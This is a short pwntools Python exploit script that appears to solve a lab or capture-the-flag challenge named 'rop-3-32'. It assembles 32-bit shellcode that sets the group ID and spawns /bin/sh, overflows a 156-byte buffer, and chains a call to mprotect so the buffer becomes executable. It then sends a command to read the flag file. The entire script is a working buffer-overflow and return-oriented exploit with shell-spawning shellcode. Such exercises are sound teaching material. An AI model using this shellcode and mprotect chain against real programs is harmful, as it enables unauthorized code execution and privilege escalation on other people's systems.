from pwn import *
import re

elf = ELF('./rop-3-32')
io = elf.process()

# 32-bit shellcode from the earlier challenges
shellcode_asm = '''
    .att_syntax
    .att_mnemonic
    
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f6e
    push $0x69622f2f
    
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
'''

shellcode = asm(shellcode_asm)

# function addresses
mprotect_addr = elf.symbols['mprotect']

g_buf = 0x804a060
g_buf_aligned = 0x804a000

payload = shellcode
payload += b"A" * (156 - len(shellcode)) # padding
payload += p32(mprotect_addr) # mprotect
payload += p32(g_buf) # return address
payload += p32(g_buf_aligned) # address
payload += p32(0x1000) # size
payload += p32(7) # RWX

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat /home/labs/unit5/rop-3-32/flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
